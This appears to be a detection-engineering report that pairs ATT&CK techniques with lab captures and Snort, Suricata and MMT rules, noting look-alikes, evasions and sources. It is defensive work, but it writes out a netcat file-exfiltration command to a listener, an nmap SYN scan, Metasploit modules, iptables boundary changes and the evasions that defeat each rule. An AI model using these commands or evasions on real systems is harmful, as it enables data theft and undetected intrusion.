**Attack.** The adversary uploads collected files from the host to Google Drive through the Drive REST API on www.googleapis.com (for example with a script or rclone), so the exfiltration hides inside ordinary HTTPS to Google.

**Signal.** TLS ClientHello, client to server, with server_name exactly `www.googleapis.com` (Snort 1091560 and Suricata 1092528). This is presence-only and weaker than the OneDrive rules: the host serves many non-Drive Google APIs, so benign Google API clients carry the same SNI, and the upload path is encrypted.

**Rule logic.** Snort 1091560: the same shape as 1091555 with content `|00 00 12|www.googleapis.com`. Suricata 1092528: `tls.sni` content with bsize 18. No thresholds; 3 alerts per engine on the lab trace. Evidence: presence-only, on a lab reimplementation over real TLS; the Suricata writer calls it the weakest rule of the group, the Snort writer weaker than 1091555. The Snort writer found no ET Open rule for this SNI. No MMT rule: the MMT writer found the SNI used by essentially every Chrome, Android and Google API client and the lab flows too small for volume baselines.

**Look-alikes.** Any Google API client (Drive, YouTube Data, Calendar and others) using this host; the rules do not tell them apart, and a high false-positive rate is expected on enterprise traffic.

**Evasions.** Other Drive hosts (drive.google.com, content.googleapis.com, `*.googleusercontent.com`), HTTP/3 over QUIC, ECH, domain fronting, or another storage provider.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1567/002/ — Exfiltration to Cloud Storage
- Attack: https://developers.google.com/drive/api/guides/manage-uploads — Drive uploads use www.googleapis.com/upload/drive/v3/files
- Detection: https://docs.suricata.io/en/suricata-7.0.0/rules/tls-keywords.html — tls.sni sticky buffer

**References.**
- ATT&CK: T1567.002 https://attack.mitre.org/techniques/T1567/002/ — Exfiltration Over Web Service: Exfiltration to Cloud Storage
- CAPEC: none found — searched: fetch_intel.py T1567.002 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK T1567.002 page, ET Open

### No rule (T1585.001-Establish_Accounts-TCP) — T1585.001 Establish Accounts: Social Media Accounts

**Attack.** The adversary creates persona accounts on social and developer sites (GitHub, Facebook, Microsoft) to support later operations. On the wire this is an ordinary web sign-up to the provider, usually done from attacker infrastructure before any compromise.

**Signal.** None usable. The real sites are HTTPS-only, so only the SNI (github.com, facebook.com, signup.live.com) is visible, identical to any user visiting or signing up. The lab trace shows a cleartext POST /signup with a brand Host header, which the real providers do not serve; it is a lab convenience, and the lab trace is a reimplementation.

**Rule logic.** No rule was written in any engine (MMT, Snort or Suricata), and there is no rule file for this capture. A rule on the lab's cleartext requests would detect the lab, not the technique, and a presence-only sign-up SNI rule would flag ordinary users. Suricata reserved sid 1092529 unused. Unlike the cloud-storage captures, where the SNI is the transfer channel itself, contacting a social site is baseline behaviour.

**Look-alikes.** Every user browsing or registering on these sites looks the same as the attack, which is why no rule exists.

**Evasions.** Nothing to evade on the defended network: ATT&CK places this technique largely outside defender visibility, and the activity rarely crosses the victim's network.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1585/001/ — Establish Accounts: Social Media Accounts
- Detection: none found — searched: rulegen/mmt-G3.md, rulegen/snort-G3.md, rulegen/suricata-G3.md (no network signal outside the lab artefact)

**References.**
- ATT&CK: T1585.001 https://attack.mitre.org/techniques/T1585/001/ — Establish Accounts: Social Media Accounts
- CAPEC: none found — searched: the three writer reports for the capture
- CVE: none found — searched: the ATT&CK page fetched by the writers (account creation, no vulnerability)

### Rules 433, 434, 1091590 and 1092590 — T1018 Remote System Discovery (nmap SYN and service scan, plus the ARP sweep mode)

**Attack.** From a foothold, the adversary runs nmap as root with a SYN and version scan (`-sS -sV --top-ports 100`). nmap writes one raw SYN to each port, reads the SYN/ACK or RST that comes back, then grabs banners from open ports, giving a map of live systems and services. On the local segment, nmap's host discovery (`-sn`) sends an ARP who-has for every address instead; the lab records this as the extra mode nmap-sweep.

**Signal.** TCP, scanner to target: bare SYNs with window 1024. MMT 433 also requires a 24-byte TCP header whose only option is MSS 1460; Snort 1091590 requires no payload and DF clear; Suricata 1092590 requires the 24-byte header with MSS first. This is distinctive because nmap's raw packet builder sets window 1024 and only the MSS option, while OS stacks open with windows such as 64240 and a 40-byte header (the benign SYNs in the lab). MMT 434 sees the ARP form: requests from one sender to 20 distinct targets in 5 s, which a normal host or router never does.

**Rule logic.** MMT 433: one packet, `tcp.flags == 2`, `tcp.window == 1024`, `tcp.data_offset == 6`, `tcp.mss == 1460`, one alert per probe (100 on the lab scan). MMT 434: ARP op 1 plus `em_arpsweep`, a per-sender 5 s tumbling window that alerts once at the 20th distinct target. Snort 1091590: `flags:S,12; ack:0; dsize:0; fragbits:!D; window:1024;` with detection_filter by source, 20 in 10 s (80 alerts). Suricata 1092590: `flow:stateless; flags:S,12; ack:0; window:1024`, `tcp.hdr` content MSS at offset 20 with bsize 24, detection_filter by source, 20 in 30 s (80 alerts). Evidence: real nmap 7.94SVN for every rule; the writers gave no strength grade beyond provenance. No Snort or Suricata rule for the ARP mode: neither engine runs text rules on ARP.

**Look-alikes.** Other raw-socket scanners that copy nmap's SYN (nping with defaults, some masscan or Metasploit settings) are matched, which is acceptable for discovery. Routers or inventory tools that ARP-scan their segment, or a gateway refreshing many entries after a reboot, can trip 434. No benign trace matched any of the four rules.

**Evasions.** A connect scan (`-sT`), a changed window (`--win`) or extra options, a scan slower than the Snort and Suricata thresholds, or a scan spread over several sources evades the SYN rules. A slow ARP sweep, or discovery by ICMP or TCP, evades 434.

**Sources.**
- Attack: https://nmap.org/book/synscan.html — what nmap -sS sends and how it reads replies
- Attack: https://raw.githubusercontent.com/nmap/nmap/master/tcpip.cc — window 1024 when the caller gives none
- Attack: https://nmap.org/book/man-host-discovery.html — on a local ethernet network nmap discovers hosts with ARP requests
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-scan.rules — ET SCAN NMAP -sS window 1024 (sid 2009582)

**References.**
- ATT&CK: T1018 https://attack.mitre.org/techniques/T1018/ — Remote System Discovery; T1046 https://attack.mitre.org/techniques/T1046/ — Network Service Discovery
- CAPEC: CAPEC-287 https://capec.mitre.org/data/definitions/287.html — TCP SYN Scan; CAPEC-292 https://capec.mitre.org/data/definitions/292.html — Host Discovery; CAPEC-300 https://capec.mitre.org/data/definitions/300.html — Port Scanning
- CVE: none found — searched: attack.mitre.org T1018 and T1046 pages, nmap documentation, ET Open emerging-scan.rules (a scan exploits no vulnerability)

### Rules 435, 1091595 and 1092591 — T1602.001 Data from Configuration Repository: SNMP (Metasploit snmp_enum MIB walk)

**Attack.** With the default read community `public`, the adversary runs Metasploit's `auxiliary/scanner/snmp/snmp_enum` against a device. It reads the system objects with GetRequest, then walks the interface, address, route, TCP/UDP and software tables with GetNext, dumping the device's configuration and inventory. The lab trace is a reimplementation of the module from its 6.4.0 source, run against a real net-snmp 5.9.4 agent.

**Signal.** SNMP over UDP to port 161, manager to agent. MMT 435 and Snort 1091595: GetNextRequest (PDU tag 0xA1) or GetBulkRequest (0xA5), 20 from one source within 10 s. Suricata 1092591: GetNext PDUs whose community is exactly `public`, more than 10 from one source within 60 s. This is distinctive because monitoring systems poll fixed OIDs with GetRequest at intervals, while a burst of GetNext or GetBulk is a table walk; ATT&CK's analytic names repeated GETBULK/GETNEXT requests.

**Rule logic.** MMT 435: `udp.dest_port == 161` and `em_snmpwalk`, which parses the BER header in `udp.p_payload` and counts walk PDUs per source and agent in a 10 s tumbling window, alerting at the 20th; a DPI WORKAROUND because the snmp dissector has no PDU field. Snort 1091595: `content:"|02 01|",depth 5`, a pcre for v1/v2c and the community, `byte_jump` over the community, a pcre for tag 0xA1 or 0xA5, detection_filter by source 20 in 10 s (102 alerts). Suricata 1092591: `snmp.pdu_type:1`, `snmp.community; content:"public"; bsize:6`, detection_filter by source 10 in 60 s (112 alerts). Evidence for all three: reimplementation trace, no further strength grade recorded.

**Look-alikes.** An administrator's snmpwalk or an NMS discovery sweep is matched by all three rules (Suricata only with `public`). The hard negative snmp-nms-public, Get polling with v1 and `public`, gave 0 alerts in every engine.

**Evasions.** SNMPv3 with privacy, a slow walk, a dump done with GetRequest only, a port other than 161, or a walk spread over sources evades all three. A non-default community or a GetBulk walk evades Suricata 1092591; a long-form BER community length evades Snort 1091595.

**Sources.**
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/modules/auxiliary/scanner/snmp/snmp_enum.rb — gets the system OIDs, then walks the MIB tables with community public
- Attack: https://www.rfc-editor.org/rfc/rfc3416.txt — GetNextRequest and GetBulkRequest PDUs
- Detection: https://attack.mitre.org/techniques/T1602/001/ — DET0453: abnormal queries for large sets of OIDs, repeated GETBULK/GETNEXT requests

**References.**
- ATT&CK: T1602.001 https://attack.mitre.org/techniques/T1602/001/ — Data from Configuration Repository: SNMP (MIB Dump)
- CAPEC: CAPEC-150 https://capec.mitre.org/data/definitions/150.html — Collect Data from Common Resource Locations
- CVE: none found — searched: attack.mitre.org T1602.001, snmp_enum.rb, ET Open emerging-snmp.rules (abuse of a weak community, not a vulnerability)

### Rules 436, 1091600, 1091601, 1092592 and 1092598 — T1011 Exfiltration Over Other Network Medium (netcat raw upload to an HTTP-alternate port)

**Attack.** On the victim, the adversary pipes a plaintext file into netcat (`nc -N host 8080 < file`) toward a listener it controls (`nc -l -p 8080`). The bytes leave as a bare TCP stream with no application framing, on a port usually allowed for HTTP proxies. The capture names TCP and netcat, so all three rules target this wired leg; the change of medium (Wi-Fi, cellular) that ATT&CK describes cannot be seen on a wired capture.

**Signal.** TCP, client to server, to port 8080 (MMT 436 also 8000 and 8888): client data that is neither an HTTP request nor TLS. MMT 436 judges the first payload of a connection whose SYN was seen (client first, at least 16 bytes); Snort 1091600 wants more than 200 bytes starting with 64 printable bytes; Suricata 1092592 more than 512 bytes, 64 printable bytes, no `HTTP/1.`. This is distinctive because clients of these ports speak HTTP or TLS first.

**Rule logic.** MMT 436: `em_rawalt` on every TCP packet keeps a flow slot from the client SYN, decides on the first payload, and stays silent when the server speaks first; one alert per connection. Snort: helper 1091601 sets flowbit `g4_t1011_http` with noalert on flows carrying an HTTP request line; 1091600 requires `flowbits:isnotset`, `dsize:>200`, no `|16 03|` at depth 2, a negated method pcre and the printable pcre. Suricata: helper 1092598 sets `us26.g4.t1011.http` with noalert; 1092592 adds `dsize:>512` and the same checks. Each fired once on nc-exfil. Evidence: real netcat for all; the Snort writer labels 1091600 heuristic.

**Look-alikes.** Custom plaintext or binary protocols on these ports fire. HTTP (curl to http.server, nmap -sV probes, the Caldera beacon to 8888) and TLS gave 0 alerts. The Suricata writer marks the exclusion of a large HTTP POST body as UNTESTED.

**Evasions.** Another port, a fake HTTP request line before the data, TLS wrapping, encryption or compression (fails the printable tests in Snort and Suricata), small segments, or a flow that started before the capture.

**Sources.**
- Attack: https://man.openbsd.org/nc.1 — nc connects to or listens on arbitrary TCP ports and sends stdin raw
- Attack: https://attack.mitre.org/techniques/T1011/ — exfiltration over a medium other than the C2 channel
- Detection: https://attack.mitre.org/techniques/T1571/ — DET0227: protocols inconsistent with the assigned port

**References.**
- ATT&CK: T1011 https://attack.mitre.org/techniques/T1011/ — Exfiltration Over Other Network Medium; T1048.003 https://attack.mitre.org/techniques/T1048/003/ — Exfiltration Over Unencrypted Non-C2 Protocol; T1571 https://attack.mitre.org/techniques/T1571/ — Non-Standard Port
- CAPEC: none found — searched: fetch_intel.py --capec T1011 with the MITRE CAPEC STIX bundle (no mapping)
- CVE: none found — searched: attack.mitre.org T1011 and T1048.003, nc(1) (no vulnerability involved)

### Rules 437, 1091605 and 1092593 — T1542.005 Pre-OS Boot: TFTP Boot (network-device OS image fetched or planted over TFTP)

**Attack.** The adversary points a network device's boot configuration at a TFTP server it controls, or plants a modified image on the server the device already uses. At reload the device netboots the unauthorized image. The lab produces both legs with real tftp-hpa 5.2: an RRQ of `c2960x-universalk9-mz.152-7.E6.bin` and a WRQ of the same name. The SSH step that changes the boot setting is not in the capture.

**Signal.** TFTP over UDP to port 69, client to server: a read (opcode 1) or write (opcode 2) request in octet mode whose file name ends in an image extension. MMT 437 accepts .bin, .pkg, .img and .swi; Snort 1091605 .bin and .pkg; Suricata 1092593 .bin, .img, .pkg, .tar, .tgz and .iso. This is distinctive because routine TFTP moves configuration files in netascii (tftp-config: startup-config.txt), while an OS image crossing TFTP is a rare boot or upgrade event.

**Rule logic.** MMT 437: one packet, `udp.dest_port == 69` and `em_tftp_image`, which reads opcode, file name and mode from `udp.p_payload`; a DPI WORKAROUND, as the tftp dissector has no fields. Snort 1091605: `content:"|00|",depth 1` and an anchored pcre for opcode, name, extension and `octet`. Suricata 1092593: fast pattern `content:"octet|00|"; nocase` and the same kind of anchored pcre. One alert per request: each rule fired once on each attack trace. Evidence: real tool for all three; the Snort writer calls 1091605 a policy rule, as a legitimate upgrade looks the same.

**Look-alikes.** Authorized image upgrades, ROMMON recovery and IP-phone or AP firmware fire. PXE loaders (pxelinux.0, .efi) do not; a PXE initrd.img fires MMT 437 and Suricata 1092593 but not Snort 1091605. None of the rules can tell a rogue server from the approved one.

**Evasions.** A renamed image, netascii mode, a port other than 69, or delivery over FTP, SCP or HTTP evades the rules; the boot-configuration change itself runs inside encrypted SSH.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1542/005/ — netbooting an unauthorized network-device image from a malicious TFTP server
- Attack: https://www.rfc-editor.org/rfc/rfc1350.txt — RRQ/WRQ opcode, file name and mode strings
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-tftp.rules — GPL TFTP Get/Put rules key on the same opcode

**References.**
- ATT&CK: T1542.005 https://attack.mitre.org/techniques/T1542/005/ — Pre-OS Boot: TFTP Boot
- CAPEC: none found — searched: fetch_intel.py --capec T1542.005 with the MITRE CAPEC STIX bundle (no mapping)
- CVE: none found — searched: attack.mitre.org T1542.005, RFC 1350, ET Open emerging-tftp.rules (configuration abuse, no vulnerability)

### Rules 438, 1091610 and 1092594 — T1105 Ingress Tool Transfer (FTP RETR of an executable from a Metasploit FTP server)

**Attack.** From a compromised host, the adversary logs in to an FTP server it runs (Metasploit's `auxiliary/server/ftp`) and downloads its tooling with `RETR tool.exe`; the executable arrives on the data connection and is then run. The lab's server side is a reimplementation of the Metasploit module, with the real tnftp client; the executable is an inert stub.

**Signal.** FTP control channel, client to server: a RETR command whose file name ends in an executable or script extension (.exe, .dll, .scr, .ps1, .bat, .msi, .vbs, .hta, .elf and others; each engine has its own list). This is distinctive because business FTP moves documents, reports and archives (ftp-benign: RETR of a .txt report), not executables.

**Rule logic.** MMT 438: one packet; it parses the command word, a complete line and the extension from `tcp.p_payload`, on any port. Snort 1091610: TCP to port 21, `flow:to_server,established; content:"RETR",depth 4,nocase` and an anchored pcre on the extension. Suricata 1092594: `alert ftp`, the same content and pcre. One alert per command line: each fired once on ftp-c2-download, and also once on ftp-lateral-download (the T1570 download leg), by design. Suricata 1092595 also fires on this trace. Evidence: reimplementation trace for all three; no strength grade recorded.

**Look-alikes.** Software mirrors serving installers over FTP and IT staff fetching scripts fire. Document and archive transfers and nmap's FTP banner probe do not. No rule separates an external C2 server from an internal one, because no address variable was used.

**Evasions.** A renamed tool (.txt, .zip, no extension), FTPS or SFTP, a download over HTTP or SMB, or (for Snort) FTP on a port other than 21 evades the rules. The file content (an MZ header) is not checked.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1105/ — tools transferred from an external system through protocols such as ftp
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/lib/msf/core/exploit/remote/ftp_server.rb — the Metasploit FTP server mixin
- Attack: https://www.rfc-editor.org/rfc/rfc959.txt — RETR, STOR, STOU and APPE commands
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-ftp.rules — ET FTP Outbound Java Downloading jar over FTP (sid 2016688) matches RETR with an executable extension

**References.**
- ATT&CK: T1105 https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer; T1570 https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer
- CAPEC: none found — searched: fetch_intel.py --capec T1105 and T1570 with the MITRE CAPEC STIX bundle (no mapping)
- CVE: none found — searched: attack.mitre.org T1105, ftp_server.rb, ET Open emerging-ftp.rules

### Rules 439, 1091615 and 1092595 — T1570 Lateral Tool Transfer (FTP STOR and RETR of executables between internal hosts)

**Attack.** With one host compromised, the adversary moves a tool to another internal host through its FTP service: it pushes with `STOR lateral_tool.exe` or pulls a staged copy with `RETR tool.exe`. The capture's tool is Metasploit, whose FTP server refuses STOR, so the lab used real vsftpd 3.0.5 and the tnftp client for both directions.

**Signal.** FTP control channel, client to server: an upload command (STOR, STOU or APPE) whose file name ends in an executable or script extension. Suricata 1092595 also accepts RETR. This is distinctive because ordinary FTP uploads are documents and data (ftp-benign: STOR of a .txt file).

**Rule logic.** MMT 439: one packet; the RETR test of 438 applied to STOR, STOU and APPE in `tcp.p_payload`, on any port. Snort 1091615: TCP to port 21, `flow:to_server,established` and an anchored pcre on STOR, APPE or STOU plus the extension. Suricata 1092595: `alert ftp`, an anchor `content:" "; offset:4; depth:1` and a pcre on STOR, APPE or RETR. Results: MMT 439 and Snort 1091615 fire once on ftp-lateral-upload, and the download leg ftp-lateral-download is covered by MMT 438 and Snort 1091610; Suricata 1092595 fires once on each mode and also on the T1105 trace. Evidence: real tools for all three; no strength grade recorded.

**Look-alikes.** Admins deploying installers or scripts by FTP fire. Document uploads do not. Ingress and lateral transfers look the same on the wire; only the network position of the server separates them, which these rules without HOME_NET cannot express.

**Evasions.** Renamed or extension-less tools, FTPS or SFTP, SMB admin shares (the more common lateral path), SCP or HTTP evade the rules.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1570/ — tools copied between internal systems with ftp and other native tools
- Attack: https://www.rfc-editor.org/rfc/rfc959.txt — STOR, STOU, APPE and RETR command syntax
- Detection: https://attack.mitre.org/techniques/T1570/ — DET0183: ftp transfers of executables to internal systems, followed by execution

**References.**
- ATT&CK: T1570 https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer; T1105 https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer
- CAPEC: none found — searched: fetch_intel.py --capec T1105 and T1570 with the MITRE CAPEC STIX bundle (no mapping)
- CVE: none found — searched: attack.mitre.org T1570, RFC 959, ET Open emerging-ftp.rules

### Rules 440, 1091620 and 1092596 — T1568.001 Dynamic Resolution: Fast Flux DNS (BIND zone rotating short-TTL A records)

**Attack.** The adversary hides its C2 server behind a fast-flux name: its authoritative server answers each lookup with several A records with a short TTL and keeps swapping them, so blocking one address does not cut the channel. The lab uses real BIND 9.18.39 answering `www.flux.invalid` with 5 A records at TTL 30, rotated every 2 s, queried with dig.

**Signal.** DNS over UDP from port 53, server to client: responses packing several short-TTL A records. MMT 440: at least 3 A records each with TTL of 300 s or less, and 10 distinct addresses per question name within 300 s. Snort 1091620: 4 consecutive A records each with TTL of 180 s or less. Suricata 1092596: 5 consecutive A records with TTL under 256 s, the 3rd such response to one client within 120 s. This is distinctive because ordinary names answer with one or two addresses and TTLs of minutes to days (dns-benign: 3600 and 86400 s).

**Rule logic.** MMT 440: `udp.src_port == 53` and `em_fastflux`, which parses `udp.p_payload`, follows name compression, and adds A addresses to a per-name set; a DPI WORKAROUND, as `dns.answers` is never extracted. Snort 1091620: `byte_test` on the QR bit and ANCOUNT, then four chained `content:"|00 01 00 01 00 00|"` plus TTL `byte_test` and RDLENGTH checks (15 alerts); the rotation needs memory across responses, a Snort gap. Suricata 1092596: the same header tests, a pcre for 5 back-to-back A records, detection_filter by destination 2 in 120 s (13 alerts). Evidence: real tools for all three; no strength grade recorded.

**Look-alikes.** CDN and cloud load-balancer names returning many short-TTL A records are the classic confusion. Snort and Suricata cannot tell them apart; MMT 440 needs the address set to grow to 10, but its CDN case is UNTESTED, as no benign trace has multi-A answers.

**Evasions.** Fewer A records per answer than each rule needs, longer TTLs, AAAA-only flux, DNS over TCP, DoH or DoT, uncompressed names (Snort, Suricata), slow rotation (MMT), or double flux (rotating NS records).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1568/001/ — many IPs swapped at high frequency behind one name, short TTL
- Attack: https://unit42.paloaltonetworks.com/fast-flux-101/ — fast-flux networks set a small TTL and rotate A records over proxy bots
- Detection: https://www.icann.org/en/system/files/files/sac-025-en.pdf — ICANN SSAC SAC025: fast-flux A records with TTLs of 1-3 minutes, short TTLs as a signature

**References.**
- ATT&CK: T1568.001 https://attack.mitre.org/techniques/T1568/001/ — Dynamic Resolution: Fast Flux DNS
- CAPEC: none found — searched: fetch_intel.py --capec T1568.001 with the MITRE CAPEC STIX bundle (no mapping)
- CVE: none found — searched: attack.mitre.org T1568.001, ICANN SAC025, Unit 42 Fast Flux 101

### Rules 441, 1091625 and 1092597 — T1200 Hardware Additions (SSH to an added device running Dropbear; presence-only)

**Attack.** The adversary plugs an implant (a small single-board computer, a rogue access point or a modified router) into the network and reaches it over SSH for a foothold in the segment. The lab models the added device as a host running the embedded SSH server Dropbear 2022.83 that the attacker logs into with an OpenSSH client; an implant running OpenSSH is just as plausible, so this is a modelling choice of the lab.

**Signal.** SSH over TCP, server to client: the identification string `SSH-2.0-dropbear` (MMT 441 accepts either direction). This is distinctive because managed servers and workstations announce OpenSSH or a vendor build (every other SSH trace here: OpenSSH 9.6p1), so a Dropbear banner reveals an embedded device. It names the device class, not the intrusion.

**Rule logic.** MMT 441: one packet, the first 16 bytes of `tcp.p_payload` compared with the banner; a DPI WORKAROUND, as the ssh dissector exposes no banner. Snort 1091625: `flow:to_client,established; content:"SSH-2.0-dropbear",depth 16`. Suricata 1092597: `alert ssh`, `ssh.software; content:"dropbear"; nocase; startswith`. One alert per session; each fired once on ssh-hw-addition. Evidence: real Dropbear for all three. Strength: MMT records 441 as a presence/inventory rule with weak evidence; Snort and Suricata record 1091625 and 1092597 as presence-only.

**Look-alikes.** Routers, NAS boxes, OpenWrt access points, IoT and OT devices that ship Dropbear fire on every admin login and must be allow-listed. OpenSSH sessions (ssh-benign, scp-benign and the four OpenSSH attack traces) gave 0 alerts in every engine.

**Evasions.** An implant running OpenSSH, a modified banner, an implant that calls out over another protocol or a reverse tunnel, or one that only taps passively evades all three.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1200/ — hardware added to a network as an access vector
- Attack: https://matt.ucc.asn.au/dropbear/dropbear.html — Dropbear, a small SSH server for embedded Linux systems such as wireless routers
- Detection: https://rules.emergingthreats.net/open/snort-2.9.0/emerging-all.rules — ET Open 2048645 uses the same Dropbear banner match for an embedded device class

**References.**
- ATT&CK: T1200 https://attack.mitre.org/techniques/T1200/ — Hardware Additions
- CAPEC: CAPEC-440 https://capec.mitre.org/data/definitions/440.html — Hardware Integrity Attack
- CVE: none found — searched: attack.mitre.org T1200, Dropbear home page, ET Open Dropbear rules

### No rule (T1001.002-Data_Obfuscation-SSH) — T1001.002 Data Obfuscation: Steganography (steghide JPEG copied over scp)

**Attack.** A fake secret is hidden with steghide inside a JPEG cover image, and the image is copied to another host with scp (real OpenSSH 9.6p1 and steghide). The Covenant and PowerShell legs of the dataset's tool list were not reproduced.

**Signal.** None usable. The image travels inside the encrypted SSH channel; the session shows the same OpenSSH banners and KEXINIT as the benign scp trace, and scp-stego-jpg and scp-benign differ by under 0.2 kB. Steganography is invisible even in cleartext without file analysis.

**Rule logic.** No rule was written in any engine, and there is no rule file for this capture. A presence rule on scp or SSH would fire identically on ssh-benign and scp-benign and fail the same-protocol benign gate.

**Look-alikes.** Every scp transfer of an image looks the same on the wire, which is why no rule exists.

**Evasions.** Nothing to evade on the wire: detection belongs on the hosts (file stego scanning, shell history).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1001/002/ — Steganography: data hidden in images or other files
- Detection: none found — searched: rulegen/mmt-G4.md, rulegen/snort-G4.md, rulegen/suricata-G4.md (RFC 4253: everything after key exchange is encrypted)

**References.**
- ATT&CK: T1001.002 https://attack.mitre.org/techniques/T1001/002/ — Data Obfuscation: Steganography
- CVE: none found — searched: attack.mitre.org T1001.002 page (no vulnerability involved)

### No rule (T1021.004-Remote_Services-SSH) — T1021.004 Remote Services: SSH (interactive OpenSSH login)

**Attack.** The adversary logs in to another host with valid credentials over SSH and runs commands in a PTY (id, hostname, uname and ls in the lab), using real OpenSSH 9.6p1 on both ends.

**Signal.** None usable. The session itself is the technique, and it is the same as an administrator's login: identical banners and KEXINIT, encrypted content, similar sizes and timing. Telling them apart needs host novelty (the first SSH between two hosts) or credential context.

**Rule logic.** No rule was written in any engine, and there is no rule file for this capture. A learn-then-detect rule was considered by the MMT writer and rejected: the traces give no benign lead-in, and admin SSH in benign traffic would trip it; for Snort and Suricata a learned baseline is a gap.

**Look-alikes.** Every admin SSH session is indistinguishable on the wire, which is why no rule exists.

**Evasions.** Nothing to evade on the wire; the evidence is in host logs (auth.log, shell history).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1021/004/ — Remote Services: SSH with valid accounts
- Detection: none found — searched: rulegen/mmt-G4.md, rulegen/snort-G4.md, rulegen/suricata-G4.md (no content signal; host or baseline evidence only)

**References.**
- ATT&CK: T1021.004 https://attack.mitre.org/techniques/T1021/004/ — Remote Services: SSH
- CVE: none found — searched: attack.mitre.org T1021.004 page (valid-account use, no vulnerability)

### No rule (T1599.001-Network_Boundary_Bridging-SSH1 and T1599.001-Network_Boundary_Bridging-SSH2) — T1599.001 Network Boundary Bridging: Network Address Translation Traversal (iptables changes over SSH exec and PTY)

**Attack.** Over SSH, the adversary runs iptables on a boundary host to set FORWARD and OUTPUT to ACCEPT and add NAT masquerading, so internal hosts can reach out across the boundary. The first capture uses an SSH exec channel, the second an interactive PTY; both use real OpenSSH 9.6p1.

**Signal.** None usable. The iptables commands run inside encrypted SSH channels; exec and PTY sessions differ only in encrypted channel requests, and both look like the benign SSH traces. The effect, new forwarded or translated flows across the boundary, would only show in traffic after the change, which these captures do not contain.

**Rule logic.** No rule was written in any engine for either capture, and there is no rule file for them. A rule would need a before-and-after baseline of the boundary's traffic, which a single-trace signature cannot hold.

**Look-alikes.** Every admin SSH session to a firewall or router looks the same, which is why no rule exists.

**Evasions.** Nothing to evade on the wire; the change is visible in iptables audit logs and in later traffic.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1599/001/ — Network Address Translation Traversal: modifying NAT on boundary devices
- Detection: none found — searched: rulegen/mmt-G4.md, rulegen/snort-G4.md, rulegen/suricata-G4.md (encrypted commands; effect not in the captures)

**References.**
- ATT&CK: T1599.001 https://attack.mitre.org/techniques/T1599/001/ — Network Boundary Bridging: Network Address Translation Traversal
- CVE: none found — searched: attack.mitre.org T1599.001 page (configuration change, no vulnerability)

## 1. What the published dataset contains (re-checked 2026-12-06)

- The DSpace item `f93a8df5-61ac-4c6e-9902-cb0a930fa2d2` still has the same bitstreams: `NetworkEnterprise-US26.tar.gz`,
  2,063,806,788 bytes, two READMEs (14,526 and 14,527 bytes) and the license. The item was last modified 2026-09-10.
- The archive on the DGX is the one batch 2 checked (sha256 `dbcfafe2…`): 6 pcaps, all pilot captures, and no
  `snort/` directory. It was not downloaded again, since the bitstream list and size are unchanged.
- So detection on the 35 batch-3 captures is not scored, as in batch 2. The rules wait for the authors' captures.

## 2. Technique selection (33 ids, 31 techniques, 35 captures)

The batch first takes every technique that one ET family misses in the paper's Table 4, then adds
techniques that ride the labs already being built:

- **RS1 ○ (Talos misses):** T1018, T1041, T1104, T1602.001.
- **RS2 ○ (ET Open misses):** T1001.002, T1001.003, T1011, T1021.004, T1039, T1112, T1200, T1207, T1218.010, T1496,
  T1505.003, T1534, T1537, T1567.002, T1573.002, T1585.001, T1589.002, T1599.001 (two captures), T1615, T1665, T1667.
- **Partly detected:** T1189 (both captures 1/2 in RS1 and RS2) and T1566.001/T1566.002 (1/2 in RS2).
- **Spread on the same labs:** T1087.002 (Caldera beacon lab + Samba AD), T1105 and T1570 (FTP lab), T1542.005 (TFTP
  lab), T1568.001 (BIND lab). Every one of them is ● in all six rule sets; they add tactics (Discovery, Command and
  Control, Lateral Movement, Persistence) and reuse labs at no extra cost.

The batch is larger than the 25 techniques first planned, because the 26 gap techniques alone fill it. The no-signal ones
stay in the batch as recorded "no rule" rows, as batch 2 did with T1070.005, rather than moving to batch 4.
`evidence/selection.tsv` lists the 35 captures with the paper's cells and the rules; `evidence/batch4-remaining.tsv`
lists the 22 captures (21 techniques) left for batch 4: T1008, T1020.001, T1029, T1030, T1047, T1053.002, T1090.001,
T1095, T1102.003, T1114.002, T1132.001, T1197, T1199, T1221, T1491.001, T1543.003, T1563.002, T1572, T1598.003,
T1612 (two captures) and T1659.

The writers worked in four groups, one writer per engine and group (12 writers):

| Group | Techniques | Labs (`lab/shared/G*/`) | MMT ids | Snort sids | Suricata sids |
|---|---|---|---|---|---|
| G1 AD, SMB, DCERPC | T1039, T1087.002, T1112, T1207, T1615 | samba-ad (Samba 4.19.5 AD DC + impacket 0.12.0), caldera-http | 380–384 | 1091401–1091420 | 1092401–1092408 |
| G2 email and web delivery | T1534, T1566.001, T1566.002, T1589.002, T1667, T1189 (×2), T1505.003 | smtp-delivery (Postfix 3.7.11 + swaks), http-delivery | 395–402 | 1091450–1091485 | 1092450–1092487 |
| G3 C2, encrypted channels, cloud | T1041, T1104, T1665, T1573.002, T1001.003, T1496, T1218.010, T1537, T1567.002, T1585.001 | g3-http-c2, g3-tls-c2, g3-faketls, g3-xmrig-stratum | 415–421 | 1091520–1091560 | 1092520–1092540 |
| G4 discovery, transfer, SSH | T1018, T1602.001, T1011, T1542.005, T1105, T1570, T1568.001, T1001.002, T1021.004, T1200, T1599.001 (×2) | scan, snmp, ncexfil, tftp, ftp, dns, ssh | 433–441 | 1091590–1091625 | 1092590–1092598 |

**No network signal (no rule in any engine):**
- **T1585.001, account creation on public sites:** over HTTPS only the site name is visible, and a sign-up looks like
  any other visit. The lab's cleartext POST is a lab artefact.
